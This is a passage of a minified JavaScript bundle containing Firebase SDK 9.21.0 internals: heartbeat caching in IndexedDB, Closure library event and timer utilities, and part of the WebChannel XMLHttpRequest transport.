        (this._heartbeatsCache.heartbeats =
          this._heartbeatsCache.heartbeats.filter((o) => {
            const i = new Date(o.date).valueOf();
            return Date.now() - i <= T5;
          })),
        this._storage.overwrite(this._heartbeatsCache)
      );
  }
  async getHeartbeatsHeader() {
    if (
      (this._heartbeatsCache === null && (await this._heartbeatsCachePromise),
      this._heartbeatsCache === null ||
        this._heartbeatsCache.heartbeats.length === 0)
    )
      return "";
    const t = d1(),
      { heartbeatsToSend: r, unsentEntries: n } = N5(
        this._heartbeatsCache.heartbeats,
      ),
      o = il(JSON.stringify({ version: 2, heartbeats: r }));
    return (
      (this._heartbeatsCache.lastSentHeartbeatDate = t),
      n.length > 0
        ? ((this._heartbeatsCache.heartbeats = n),
          await this._storage.overwrite(this._heartbeatsCache))
        : ((this._heartbeatsCache.heartbeats = []),
          this._storage.overwrite(this._heartbeatsCache)),
      o
    );
  }
}
function d1() {
  return new Date().toISOString().substring(0, 10);
}
function N5(e, t = S5) {
  const r = [];
  let n = e.slice();
  for (const o of e) {
    const i = r.find((a) => a.agent === o.agent);
    if (i) {
      if ((i.dates.push(o.date), p1(r) > t)) {
        i.dates.pop();
        break;
      }
    } else if ((r.push({ agent: o.agent, dates: [o.date] }), p1(r) > t)) {
      r.pop();
      break;
    }
    n = n.slice(1);
  }
  return { heartbeatsToSend: r, unsentEntries: n };
}
class R5 {
  constructor(t) {
    (this.app = t),
      (this._canUseIndexedDBPromise = this.runIndexedDBEnvironmentCheck());
  }
  async runIndexedDBEnvironmentCheck() {
    return Ih()
      ? Sh()
          .then(() => !0)
          .catch(() => !1)
      : !1;
  }
  async read() {
    return (await this._canUseIndexedDBPromise)
      ? (await I5(this.app)) || { heartbeats: [] }
      : { heartbeats: [] };
  }
  async overwrite(t) {
    var r;
    if (await this._canUseIndexedDBPromise) {
      const o = await this.read();
      return u1(this.app, {
        lastSentHeartbeatDate:
          (r = t.lastSentHeartbeatDate) !== null && r !== void 0
            ? r
            : o.lastSentHeartbeatDate,
        heartbeats: t.heartbeats,
      });
    } else return;
  }
  async add(t) {
    var r;
    if (await this._canUseIndexedDBPromise) {
      const o = await this.read();
      return u1(this.app, {
        lastSentHeartbeatDate:
          (r = t.lastSentHeartbeatDate) !== null && r !== void 0
            ? r
            : o.lastSentHeartbeatDate,
        heartbeats: [...o.heartbeats, ...t.heartbeats],
      });
    } else return;
  }
}
function p1(e) {
  return il(JSON.stringify({ version: 2, heartbeats: e })).length;
}
/**
 * @license
 * Copyright 2019 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ function j5(e) {
  Pn(new jn("platform-logger", (t) => new qh(t), "PRIVATE")),
    Pn(new jn("heartbeat", (t) => new M5(t), "PRIVATE")),
    fr(fi, f1, e),
    fr(fi, f1, "esm2017"),
    fr("fire-js", "");
}
j5("");
var P5 = "firebase",
  O5 = "9.21.0";
/**
 * @license
 * Copyright 2020 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ fr(P5, O5, "app");
var D5 =
    typeof globalThis != "undefined"
      ? globalThis
      : typeof window != "undefined"
        ? window
        : typeof global != "undefined"
          ? global
          : typeof self != "undefined"
            ? self
            : {},
  I,
  Gi = Gi || {},
  B = D5 || self;
function On() {}
function io(e) {
  var t = typeof e;
  return (
    (t = t != "object" ? t : e ? (Array.isArray(e) ? "array" : t) : "null"),
    t == "array" || (t == "object" && typeof e.length == "number")
  );
}
function nn(e) {
  var t = typeof e;
  return (t == "object" && e != null) || t == "function";
}
function B5(e) {
  return (
    (Object.prototype.hasOwnProperty.call(e, No) && e[No]) || (e[No] = ++F5)
  );
}
var No = "closure_uid_" + ((1e9 * Math.random()) >>> 0),
  F5 = 0;
function H5(e, t, r) {
  return e.call.apply(e.bind, arguments);
}
function $5(e, t, r) {
  if (!e) throw Error();
  if (2 < arguments.length) {
    var n = Array.prototype.slice.call(arguments, 2);
    return function () {
      var o = Array.prototype.slice.call(arguments);
      return Array.prototype.unshift.apply(o, n), e.apply(t, o);
    };
  }
  return function () {
    return e.apply(t, arguments);
  };
}
function Me(e, t, r) {
  return (
    Function.prototype.bind &&
    Function.prototype.bind.toString().indexOf("native code") != -1
      ? (Me = H5)
      : (Me = $5),
    Me.apply(null, arguments)
  );
}
function wn(e, t) {
  var r = Array.prototype.slice.call(arguments, 1);
  return function () {
    var n = r.slice();
    return n.push.apply(n, arguments), e.apply(this, n);
  };
}
function _e(e, t) {
  function r() {}
  (r.prototype = t.prototype),
    (e.$ = t.prototype),
    (e.prototype = new r()),
    (e.prototype.constructor = e),
    (e.ac = function (n, o, i) {
      for (
        var a = Array(arguments.length - 2), l = 2;
        l < arguments.length;
        l++
      )
        a[l - 2] = arguments[l];
      return t.prototype[o].apply(n, a);
    });
}
function Ot() {
  (this.s = this.s), (this.o = this.o);
}
var z5 = 0;
Ot.prototype.s = !1;
Ot.prototype.ra = function () {
  !this.s && ((this.s = !0), this.N(), z5 != 0) && B5(this);
};
Ot.prototype.N = function () {
  if (this.o) for (; this.o.length; ) this.o.shift()();
};
const ul = Array.prototype.indexOf
  ? function (e, t) {
      return Array.prototype.indexOf.call(e, t, void 0);
    }
  : function (e, t) {
      if (typeof e == "string")
        return typeof t != "string" || t.length != 1 ? -1 : e.indexOf(t, 0);
      for (let r = 0; r < e.length; r++) if (r in e && e[r] === t) return r;
      return -1;
    };
function Xi(e) {
  const t = e.length;
  if (0 < t) {
    const r = Array(t);
    for (let n = 0; n < t; n++) r[n] = e[n];
    return r;
  }
  return [];
}
function g1(e, t) {
  for (let r = 1; r < arguments.length; r++) {
    const n = arguments[r];
    if (io(n)) {
      const o = e.length || 0,
        i = n.length || 0;
      e.length = o + i;
      for (let a = 0; a < i; a++) e[o + a] = n[a];
    } else e.push(n);
  }
}
function Ne(e, t) {
  (this.type = e), (this.g = this.target = t), (this.defaultPrevented = !1);
}
Ne.prototype.h = function () {
  this.defaultPrevented = !0;
};
var U5 = (function () {
  if (!B.addEventListener || !Object.defineProperty) return !1;
  var e = !1,
    t = Object.defineProperty({}, "passive", {
      get: function () {
        e = !0;
      },
    });
  try {
    B.addEventListener("test", On, t), B.removeEventListener("test", On, t);
  } catch {}
  return e;
})();
function Dn(e) {
  return /^[\s\xa0]*$/.test(e);
}
var m1 = String.prototype.trim
  ? function (e) {
      return e.trim();
    }
  : function (e) {
      return /^[\s\xa0]*([\s\S]*?)[\s\xa0]*$/.exec(e)[1];
    };
function Ro(e, t) {
  return e < t ? -1 : e > t ? 1 : 0;
}
function so() {
  var e = B.navigator;
  return e && (e = e.userAgent) ? e : "";
}
function ft(e) {
  return so().indexOf(e) != -1;
}
function Yi(e) {
  return Yi[" "](e), e;
}
Yi[" "] = On;
function dl(e, t, r) {
  return Object.prototype.hasOwnProperty.call(e, t) ? e[t] : (e[t] = r(t));
}
var V5 = ft("Opera"),
  Gr = ft("Trident") || ft("MSIE"),
  pl = ft("Edge"),
  hi = pl || Gr,
  gl =
    ft("Gecko") &&
    !(so().toLowerCase().indexOf("webkit") != -1 && !ft("Edge")) &&
    !(ft("Trident") || ft("MSIE")) &&
    !ft("Edge"),
  W5 = so().toLowerCase().indexOf("webkit") != -1 && !ft("Edge");
function ml() {
  var e = B.document;
  return e ? e.documentMode : void 0;
}
var ui;
e: {
  var jo = "",
    Po = (function () {
      var e = so();
      if (gl) return /rv:([^\);]+)(\)|;)/.exec(e);
      if (pl) return /Edge\/([\d\.]+)/.exec(e);
      if (Gr) return /\b(?:MSIE|rv)[: ]([^\);]+)(\)|;)/.exec(e);
      if (W5) return /WebKit\/(\S+)/.exec(e);
      if (V5) return /(?:Version)[ \/]?(\S+)/.exec(e);
    })();
  if ((Po && (jo = Po ? Po[1] : ""), Gr)) {
    var Oo = ml();
    if (Oo != null && Oo > parseFloat(jo)) {
      ui = String(Oo);
      break e;
    }
  }
  ui = jo;
}
var K5 = {};
function Z5() {
  return dl(K5, 9, function () {
    let e = 0;
    const t = m1(String(ui)).split("."),
      r = m1("9").split("."),
      n = Math.max(t.length, r.length);
    for (let a = 0; e == 0 && a < n; a++) {
      var o = t[a] || "",
        i = r[a] || "";
      do {
        if (
          ((o = /(\d*)(\D*)(.*)/.exec(o) || ["", "", "", ""]),
          (i = /(\d*)(\D*)(.*)/.exec(i) || ["", "", "", ""]),
          o[0].length == 0 && i[0].length == 0)
        )
          break;
        (e =
          Ro(
            o[1].length == 0 ? 0 : parseInt(o[1], 10),
            i[1].length == 0 ? 0 : parseInt(i[1], 10),
          ) ||
          Ro(o[2].length == 0, i[2].length == 0) ||
          Ro(o[2], i[2])),
          (o = o[3]),
          (i = i[3]);
      } while (e == 0);
    }
    return 0 <= e;
  });
}
B.document && Gr && ml();
function Xr(e, t) {
  if (
    (Ne.call(this, e ? e.type : ""),
    (this.relatedTarget = this.g = this.target = null),
    (this.button =
      this.screenY =
      this.screenX =
      this.clientY =
      this.clientX =
        0),
    (this.key = ""),
    (this.metaKey = this.shiftKey = this.altKey = this.ctrlKey = !1),
    (this.state = null),
    (this.pointerId = 0),
    (this.pointerType = ""),
    (this.i = null),
    e)
  ) {
    var r = (this.type = e.type),
      n =
        e.changedTouches && e.changedTouches.length
          ? e.changedTouches[0]
          : null;
    if (
      ((this.target = e.target || e.srcElement),
      (this.g = t),
      (t = e.relatedTarget))
    ) {
      if (gl) {
        e: {
          try {
            Yi(t.nodeName);
            var o = !0;
            break e;
          } catch {}
          o = !1;
        }
        o || (t = null);
      }
    } else
      r == "mouseover"
        ? (t = e.fromElement)
        : r == "mouseout" && (t = e.toElement);
    (this.relatedTarget = t),
      n
        ? ((this.clientX = n.clientX !== void 0 ? n.clientX : n.pageX),
          (this.clientY = n.clientY !== void 0 ? n.clientY : n.pageY),
          (this.screenX = n.screenX || 0),
          (this.screenY = n.screenY || 0))
        : ((this.clientX = e.clientX !== void 0 ? e.clientX : e.pageX),
          (this.clientY = e.clientY !== void 0 ? e.clientY : e.pageY),
          (this.screenX = e.screenX || 0),
          (this.screenY = e.screenY || 0)),
      (this.button = e.button),
      (this.key = e.key || ""),
      (this.ctrlKey = e.ctrlKey),
      (this.altKey = e.altKey),
      (this.shiftKey = e.shiftKey),
      (this.metaKey = e.metaKey),
      (this.pointerId = e.pointerId || 0),
      (this.pointerType =
        typeof e.pointerType == "string"
          ? e.pointerType
          : q5[e.pointerType] || ""),
      (this.state = e.state),
      (this.i = e),
      e.defaultPrevented && Xr.$.h.call(this);
  }
}
_e(Xr, Ne);
var q5 = { 2: "touch", 3: "pen", 4: "mouse" };
Xr.prototype.h = function () {
  Xr.$.h.call(this);
  var e = this.i;
  e.preventDefault ? e.preventDefault() : (e.returnValue = !1);
};
var on = "closure_listenable_" + ((1e6 * Math.random()) | 0),
  G5 = 0;
function X5(e, t, r, n, o) {
  (this.listener = e),
    (this.proxy = null),
    (this.src = t),
    (this.type = r),
    (this.capture = !!n),
    (this.la = o),
    (this.key = ++G5),
    (this.fa = this.ia = !1);
}
function ao(e) {
  (e.fa = !0),
    (e.listener = null),
    (e.proxy = null),
    (e.src = null),
    (e.la = null);
}
function Ji(e, t, r) {
  for (const n in e) t.call(r, e[n], n, e);
}
function bl(e) {
  const t = {};
  for (const r in e) t[r] = e[r];
  return t;
}
const b1 =
  "constructor hasOwnProperty isPrototypeOf propertyIsEnumerable toLocaleString toString valueOf".split(
    " ",
  );
function wl(e, t) {
  let r, n;
  for (let o = 1; o < arguments.length; o++) {
    n = arguments[o];
    for (r in n) e[r] = n[r];
    for (let i = 0; i < b1.length; i++)
      (r = b1[i]), Object.prototype.hasOwnProperty.call(n, r) && (e[r] = n[r]);
  }
}
function lo(e) {
  (this.src = e), (this.g = {}), (this.h = 0);
}
lo.prototype.add = function (e, t, r, n, o) {
  var i = e.toString();
  (e = this.g[i]), e || ((e = this.g[i] = []), this.h++);
  var a = pi(e, t, n, o);
  return (
    -1 < a
      ? ((t = e[a]), r || (t.ia = !1))
      : ((t = new X5(t, this.src, i, !!n, o)), (t.ia = r), e.push(t)),
    t
  );
};
function di(e, t) {
  var r = t.type;
  if (r in e.g) {
    var n = e.g[r],
      o = ul(n, t),
      i;
    (i = 0 <= o) && Array.prototype.splice.call(n, o, 1),
      i && (ao(t), e.g[r].length == 0 && (delete e.g[r], e.h--));
  }
}
function pi(e, t, r, n) {
  for (var o = 0; o < e.length; ++o) {
    var i = e[o];
    if (!i.fa && i.listener == t && i.capture == !!r && i.la == n) return o;
  }
  return -1;
}
var Qi = "closure_lm_" + ((1e6 * Math.random()) | 0),
  Do = {};
function yl(e, t, r, n, o) {
  if (n && n.once) return xl(e, t, r, n, o);
  if (Array.isArray(t)) {
    for (var i = 0; i < t.length; i++) yl(e, t[i], r, n, o);
    return null;
  }
  return (
    (r = rs(r)),
    e && e[on] ? e.O(t, r, nn(n) ? !!n.capture : !!n, o) : vl(e, t, r, !1, n, o)
  );
}
function vl(e, t, r, n, o, i) {
  if (!t) throw Error("Invalid event type");
  var a = nn(o) ? !!o.capture : !!o,
    l = ts(e);
  if ((l || (e[Qi] = l = new lo(e)), (r = l.add(t, r, n, a, i)), r.proxy))
    return r;
  if (
    ((n = Y5()),
    (r.proxy = n),
    (n.src = e),
    (n.listener = r),
    e.addEventListener)
  )
    U5 || (o = a),
      o === void 0 && (o = !1),
      e.addEventListener(t.toString(), n, o);
  else if (e.attachEvent) e.attachEvent(_l(t.toString()), n);
  else if (e.addListener && e.removeListener) e.addListener(n);
  else throw Error("addEventListener and attachEvent are unavailable.");
  return r;
}
function Y5() {
  function e(r) {
    return t.call(e.src, e.listener, r);
  }
  const t = J5;
  return e;
}
function xl(e, t, r, n, o) {
  if (Array.isArray(t)) {
    for (var i = 0; i < t.length; i++) xl(e, t[i], r, n, o);
    return null;
  }
  return (
    (r = rs(r)),
    e && e[on] ? e.P(t, r, nn(n) ? !!n.capture : !!n, o) : vl(e, t, r, !0, n, o)
  );
}
function Cl(e, t, r, n, o) {
  if (Array.isArray(t)) for (var i = 0; i < t.length; i++) Cl(e, t[i], r, n, o);
  else
    (n = nn(n) ? !!n.capture : !!n),
      (r = rs(r)),
      e && e[on]
        ? ((e = e.i),
          (t = String(t).toString()),
          t in e.g &&
            ((i = e.g[t]),
            (r = pi(i, r, n, o)),
            -1 < r &&
              (ao(i[r]),
              Array.prototype.splice.call(i, r, 1),
              i.length == 0 && (delete e.g[t], e.h--))))
        : e &&
          (e = ts(e)) &&
          ((t = e.g[t.toString()]),
          (e = -1),
          t && (e = pi(t, r, n, o)),
          (r = -1 < e ? t[e] : null) && es(r));
}
function es(e) {
  if (typeof e != "number" && e && !e.fa) {
    var t = e.src;
    if (t && t[on]) di(t.i, e);
    else {
      var r = e.type,
        n = e.proxy;
      t.removeEventListener
        ? t.removeEventListener(r, n, e.capture)
        : t.detachEvent
          ? t.detachEvent(_l(r), n)
          : t.addListener && t.removeListener && t.removeListener(n),
        (r = ts(t))
          ? (di(r, e), r.h == 0 && ((r.src = null), (t[Qi] = null)))
          : ao(e);
    }
  }
}
function _l(e) {
  return e in Do ? Do[e] : (Do[e] = "on" + e);
}
function J5(e, t) {
  if (e.fa) e = !0;
  else {
    t = new Xr(t, this);
    var r = e.listener,
      n = e.la || e.src;
    e.ia && es(e), (e = r.call(n, t));
  }
  return e;
}
function ts(e) {
  return (e = e[Qi]), e instanceof lo ? e : null;
}
var Bo = "__closure_events_fn_" + ((1e9 * Math.random()) >>> 0);
function rs(e) {
  return typeof e == "function"
    ? e
    : (e[Bo] ||
        (e[Bo] = function (t) {
          return e.handleEvent(t);
        }),
      e[Bo]);
}
function Ce() {
  Ot.call(this), (this.i = new lo(this)), (this.S = this), (this.J = null);
}
_e(Ce, Ot);
Ce.prototype[on] = !0;
Ce.prototype.removeEventListener = function (e, t, r, n) {
  Cl(this, e, t, r, n);
};
function Ae(e, t) {
  var r,
    n = e.J;
  if (n) for (r = []; n; n = n.J) r.push(n);
  if (((e = e.S), (n = t.type || t), typeof t == "string")) t = new Ne(t, e);
  else if (t instanceof Ne) t.target = t.target || e;
  else {
    var o = t;
    (t = new Ne(n, e)), wl(t, o);
  }
  if (((o = !0), r))
    for (var i = r.length - 1; 0 <= i; i--) {
      var a = (t.g = r[i]);
      o = yn(a, n, !0, t) && o;
    }
  if (
    ((a = t.g = e), (o = yn(a, n, !0, t) && o), (o = yn(a, n, !1, t) && o), r)
  )
    for (i = 0; i < r.length; i++) (a = t.g = r[i]), (o = yn(a, n, !1, t) && o);
}
Ce.prototype.N = function () {
  if ((Ce.$.N.call(this), this.i)) {
    var e = this.i,
      t;
    for (t in e.g) {
      for (var r = e.g[t], n = 0; n < r.length; n++) ao(r[n]);
      delete e.g[t], e.h--;
    }
  }
  this.J = null;
};
Ce.prototype.O = function (e, t, r, n) {
  return this.i.add(String(e), t, !1, r, n);
};
Ce.prototype.P = function (e, t, r, n) {
  return this.i.add(String(e), t, !0, r, n);
};
function yn(e, t, r, n) {
  if (((t = e.i.g[String(t)]), !t)) return !0;
  t = t.concat();
  for (var o = !0, i = 0; i < t.length; ++i) {
    var a = t[i];
    if (a && !a.fa && a.capture == r) {
      var l = a.listener,
        c = a.la || a.src;
      a.ia && di(e.i, a), (o = l.call(c, n) !== !1 && o);
    }
  }
  return o && !n.defaultPrevented;
}
var ns = B.JSON.stringify;
function Q5() {
  var e = El;
  let t = null;
  return (
    e.g && ((t = e.g), (e.g = e.g.next), e.g || (e.h = null), (t.next = null)),
    t
  );
}
class eu {
  constructor() {
    this.h = this.g = null;
  }
  add(t, r) {
    const n = Ll.get();
    n.set(t, r), this.h ? (this.h.next = n) : (this.g = n), (this.h = n);
  }
}
var Ll = new (class {
  constructor(e, t) {
    (this.i = e), (this.j = t), (this.h = 0), (this.g = null);
  }
  get() {
    let e;
    return (
      0 < this.h
        ? (this.h--, (e = this.g), (this.g = e.next), (e.next = null))
        : (e = this.i()),
      e
    );
  }
})(
  () => new tu(),
  (e) => e.reset(),
);
class tu {
  constructor() {
    this.next = this.g = this.h = null;
  }
  set(t, r) {
    (this.h = t), (this.g = r), (this.next = null);
  }
  reset() {
    this.next = this.g = this.h = null;
  }
}
function ru(e) {
  B.setTimeout(() => {
    throw e;
  }, 0);
}
function kl(e, t) {
  gi || nu(), mi || (gi(), (mi = !0)), El.add(e, t);
}
var gi;
function nu() {
  var e = B.Promise.resolve(void 0);
  gi = function () {
    e.then(ou);
  };
}
var mi = !1,
  El = new eu();
function ou() {
  for (var e; (e = Q5()); ) {
    try {
      e.h.call(e.g);
    } catch (r) {
      ru(r);
    }
    var t = Ll;
    t.j(e), 100 > t.h && (t.h++, (e.next = t.g), (t.g = e));
  }
  mi = !1;
}
function co(e, t) {
  Ce.call(this),
    (this.h = e || 1),
    (this.g = t || B),
    (this.j = Me(this.qb, this)),
    (this.l = Date.now());
}
_e(co, Ce);
I = co.prototype;
I.ga = !1;
I.T = null;
I.qb = function () {
  if (this.ga) {
    var e = Date.now() - this.l;
    0 < e && e < 0.8 * this.h
      ? (this.T = this.g.setTimeout(this.j, this.h - e))
      : (this.T && (this.g.clearTimeout(this.T), (this.T = null)),
        Ae(this, "tick"),
        this.ga && (os(this), this.start()));
  }
};
I.start = function () {
  (this.ga = !0),
    this.T ||
      ((this.T = this.g.setTimeout(this.j, this.h)), (this.l = Date.now()));
};
function os(e) {
  (e.ga = !1), e.T && (e.g.clearTimeout(e.T), (e.T = null));
}
I.N = function () {
  co.$.N.call(this), os(this), delete this.g;
};
function is(e, t, r) {
  if (typeof e == "function") r && (e = Me(e, r));
  else if (e && typeof e.handleEvent == "function") e = Me(e.handleEvent, e);
  else throw Error("Invalid listener argument");
  return 2147483647 < Number(t) ? -1 : B.setTimeout(e, t || 0);
}
function Al(e) {
  e.g = is(() => {
    (e.g = null), e.i && ((e.i = !1), Al(e));
  }, e.j);
  const t = e.h;
  (e.h = null), e.m.apply(null, t);
}
class iu extends Ot {
  constructor(t, r) {
    super();
    (this.m = t), (this.j = r), (this.h = null), (this.i = !1), (this.g = null);
  }
  l(t) {
    (this.h = arguments), this.g ? (this.i = !0) : Al(this);
  }
  N() {
    super.N(),
      this.g &&
        (B.clearTimeout(this.g),
        (this.g = null),
        (this.i = !1),
        (this.h = null));
  }
}
function Yr(e) {
  Ot.call(this), (this.h = e), (this.g = {});
}
_e(Yr, Ot);
var w1 = [];
function Il(e, t, r, n) {
  Array.isArray(r) || (r && (w1[0] = r.toString()), (r = w1));
  for (var o = 0; o < r.length; o++) {
    var i = yl(t, r[o], n || e.handleEvent, !1, e.h || e);
    if (!i) break;
    e.g[i.key] = i;
  }
}
function Sl(e) {
  Ji(
    e.g,
    function (t, r) {
      this.g.hasOwnProperty(r) && es(t);
    },
    e,
  ),
    (e.g = {});
}
Yr.prototype.N = function () {
  Yr.$.N.call(this), Sl(this);
};
Yr.prototype.handleEvent = function () {
  throw Error("EventHandler.handleEvent not implemented");
};
function fo() {
  this.g = !0;
}
fo.prototype.Ea = function () {
  this.g = !1;
};
function su(e, t, r, n, o, i) {
  e.info(function () {
    if (e.g)
      if (i)
        for (var a = "", l = i.split("&"), c = 0; c < l.length; c++) {
          var f = l[c].split("=");
          if (1 < f.length) {
            var u = f[0];
            f = f[1];
            var g = u.split("_");
            a =
              2 <= g.length && g[1] == "type"
                ? a + (u + "=" + f + "&")
                : a + (u + "=redacted&");
          }
        }
      else a = null;
    else a = i;
    return (
      "XMLHTTP REQ (" +
      n +
      ") [attempt " +
      o +
      "]: " +
      t +
      `
` +
      r +
      `
` +
      a
    );
  });
}
function au(e, t, r, n, o, i, a) {
  e.info(function () {
    return (
      "XMLHTTP RESP (" +
      n +
      ") [ attempt " +
      o +
      "]: " +
      t +
      `
` +
      r +
      `
` +
      i +
      " " +
      a
    );
  });
}
function sr(e, t, r, n) {
  e.info(function () {
    return "XMLHTTP TEXT (" + t + "): " + cu(e, r) + (n ? " " + n : "");
  });
}
function lu(e, t) {
  e.info(function () {
    return "TIMEOUT: " + t;
  });
}
fo.prototype.info = function () {};
function cu(e, t) {
  if (!e.g) return t;
  if (!t) return null;
  try {
    var r = JSON.parse(t);
    if (r) {
      for (e = 0; e < r.length; e++)
        if (Array.isArray(r[e])) {
          var n = r[e];
          if (!(2 > n.length)) {
            var o = n[1];
            if (Array.isArray(o) && !(1 > o.length)) {
              var i = o[0];
              if (i != "noop" && i != "stop" && i != "close")
                for (var a = 1; a < o.length; a++) o[a] = "";
            }
          }
        }
    }
    return ns(r);
  } catch {
    return t;
  }
}
var vr = {},
  y1 = null;
function ss() {
  return (y1 = y1 || new Ce());
}
vr.Ta = "serverreachability";
function Tl(e) {
  Ne.call(this, vr.Ta, e);
}
_e(Tl, Ne);
function Jr(e) {
  const t = ss();
  Ae(t, new Tl(t));
}
vr.STAT_EVENT = "statevent";
function Ml(e, t) {
  Ne.call(this, vr.STAT_EVENT, e), (this.stat = t);
}
_e(Ml, Ne);
function Oe(e) {
  const t = ss();
  Ae(t, new Ml(t, e));
}
vr.Ua = "timingevent";
function Nl(e, t) {
  Ne.call(this, vr.Ua, e), (this.size = t);
}
_e(Nl, Ne);
function sn(e, t) {
  if (typeof e != "function")
    throw Error("Fn must not be null and must be a function");
  return B.setTimeout(function () {
    e();
  }, t);
}
var as = {
    NO_ERROR: 0,
    rb: 1,
    Eb: 2,
    Db: 3,
    yb: 4,
    Cb: 5,
    Fb: 6,
    Qa: 7,
    TIMEOUT: 8,
    Ib: 9,
  },
  fu = {
    wb: "complete",
    Sb: "success",
    Ra: "error",
    Qa: "abort",
    Kb: "ready",
    Lb: "readystatechange",
    TIMEOUT: "timeout",
    Gb: "incrementaldata",
    Jb: "progress",
    zb: "downloadprogress",
    $b: "uploadprogress",
  };
function ls() {}
ls.prototype.h = null;
function v1(e) {
  return e.h || (e.h = e.i());
}
var ho = { OPEN: "a", vb: "b", Ra: "c", Hb: "d" };
function cs() {
  Ne.call(this, "d");
}
_e(cs, Ne);
function fs() {
  Ne.call(this, "c");
}
_e(fs, Ne);
var bi;
function uo() {}
_e(uo, ls);
uo.prototype.g = function () {
  return new XMLHttpRequest();
};
uo.prototype.i = function () {
  return {};
};
bi = new uo();
function an(e, t, r, n) {
  (this.l = e),
    (this.j = t),
    (this.m = r),
    (this.W = n || 1),
    (this.U = new Yr(this)),
    (this.P = hu),
    (e = hi ? 125 : void 0),
    (this.V = new co(e)),
    (this.I = null),
    (this.i = !1),
    (this.s = this.A = this.v = this.L = this.G = this.Y = this.B = null),
    (this.F = []),
    (this.g = null),
    (this.C = 0),
    (this.o = this.u = null),
    (this.aa = -1),
    (this.J = !1),
    (this.O = 0),
    (this.M = null),
    (this.ca = this.K = this.ba = this.S = !1),
    (this.h = new Rl());
}
function Rl() {
  (this.i = null), (this.g = ""), (this.h = !1);
}
var hu = 45e3,
  wi = {},
  Bn = {};
I = an.prototype;
I.setTimeout = function (e) {
  this.P = e;
};
function yi(e, t, r) {
  (e.L = 1), (e.v = go(xt(t))), (e.s = r), (e.S = !0), jl(e, null);
}
function jl(e, t) {
  (e.G = Date.now()), ln(e), (e.A = xt(e.v));
  var r = e.A,
    n = e.W;
  Array.isArray(n) || (n = [String(n)]),
    zl(r.i, "t", n),
    (e.C = 0),
    (r = e.l.I),
    (e.h = new Rl()),
    (e.g = cc(e.l, r ? t : null, !e.s)),
    0 < e.O && (e.M = new iu(Me(e.Pa, e, e.g), e.O)),
    Il(e.U, e.g, "readystatechange", e.nb),
    (t = e.I ? bl(e.I) : {}),
    e.s
      ? (e.u || (e.u = "POST"),
        (t["Content-Type"] = "application/x-www-form-urlencoded"),
        e.g.ha(e.A, e.u, e.s, t))
      : ((e.u = "GET"), e.g.ha(e.A, e.u, null, t)),
    Jr(),
    su(e.j, e.u, e.A, e.m, e.W, e.s);
}
I.nb = function (e) {
  e = e.target;
  const t = this.M;
  t && wt(e) == 3 ? t.l() : this.Pa(e);
};
I.Pa = function (e) {
  try {
    if (e == this.g)
      e: {
        const u = wt(this.g);
        var t = this.g.Ia();
        const g = this.g.da();
        if (
          !(3 > u) &&
          (u != 3 || hi || (this.g && (this.h.h || this.g.ja() || L1(this.g))))
        ) {
          this.J || u != 4 || t == 7 || (t == 8 || 0 >= g ? Jr(3) : Jr(2)),
            po(this);
          var r = this.g.da();
          this.aa = r;
          t: if (Pl(this)) {
            var n = L1(this.g);
            e = "";
            var o = n.length,
              i = wt(this.g) == 4;
            if (!this.h.i) {
              if (typeof TextDecoder == "undefined") {
                Vt(this), Br(this);
                var a = "";
                break t;
              }
              this.h.i = new B.TextDecoder();
            }
            for (t = 0; t < o; t++)
              (this.h.h = !0),
                (e += this.h.i.decode(n[t], { stream: i && t == o - 1 }));
            n.splice(0, o), (this.h.g += e), (this.C = 0), (a = this.h.g);
          } else a = this.g.ja();
          if (
            ((this.i = r == 200),
            au(this.j, this.u, this.A, this.m, this.W, u, r),
            this.i)
          ) {
            if (this.ba && !this.K) {
              t: {
                if (this.g) {
                  var l,
                    c = this.g;
                  if (
                    (l = c.g
                      ? c.g.getResponseHeader("X-HTTP-Initial-Response")
                      : null) &&
                    !Dn(l)
                  ) {
                    var f = l;
                    break t;
                  }
                }
                f = null;
              }
              if ((r = f))
                sr(
                  this.j,
                  this.m,
                  r,
                  "Initial handshake response via X-HTTP-Initial-Response",
                ),
                  (this.K = !0),
                  vi(this, r);
              else {
                (this.i = !1), (this.o = 3), Oe(12), Vt(this), Br(this);
                break e;
              }
            }
            this.S
              ? (Ol(this, u, a),
                hi &&
                  this.i &&
                  u == 3 &&
                  (Il(this.U, this.V, "tick", this.mb), this.V.start()))
              : (sr(this.j, this.m, a, null), vi(this, a)),
              u == 4 && Vt(this),
              this.i &&
                !this.J &&
                (u == 4 ? ic(this.l, this) : ((this.i = !1), ln(this)));
          } else
            r == 400 && 0 < a.indexOf("Unknown SID")
              ? ((this.o = 3), Oe(12))
              : ((this.o = 0), Oe(13)),
              Vt(this),
              Br(this);
        }
      }
  } catch {
  } finally {
  }
};
function Pl(e) {
  return e.g ? e.u == "GET" && e.L != 2 && e.l.Ha : !1;
}
function Ol(e, t, r) {
  let n = !0,
    o;
  for (; !e.J && e.C < r.length; )
    if (((o = uu(e, r)), o == Bn)) {
      t == 4 && ((e.o = 4), Oe(14), (n = !1)),
        sr(e.j, e.m, null, "[Incomplete Response]");
      break;
    } else if (o == wi) {
      (e.o = 4), Oe(15), sr(e.j, e.m, r, "[Invalid Chunk]"), (n = !1);
      break;
    } else sr(e.j, e.m, o, null), vi(e, o);
  Pl(e) && o != Bn && o != wi && ((e.h.g = ""), (e.C = 0)),
    t != 4 || r.length != 0 || e.h.h || ((e.o = 1), Oe(16), (n = !1)),
    (e.i = e.i && n),
    n
      ? 0 < r.length &&
        !e.ca &&
        ((e.ca = !0),
        (t = e.l),
        t.g == e &&
          t.ca &&
          !t.L &&
          (t.j.info(
            "Great, no buffering proxy detected. Bytes received: " + r.length,
          ),
          bs(t),
          (t.L = !0),
          Oe(11)))
      : (sr(e.j, e.m, r, "[Invalid Chunked Response]"), Vt(e), Br(e));
}
I.mb = function () {
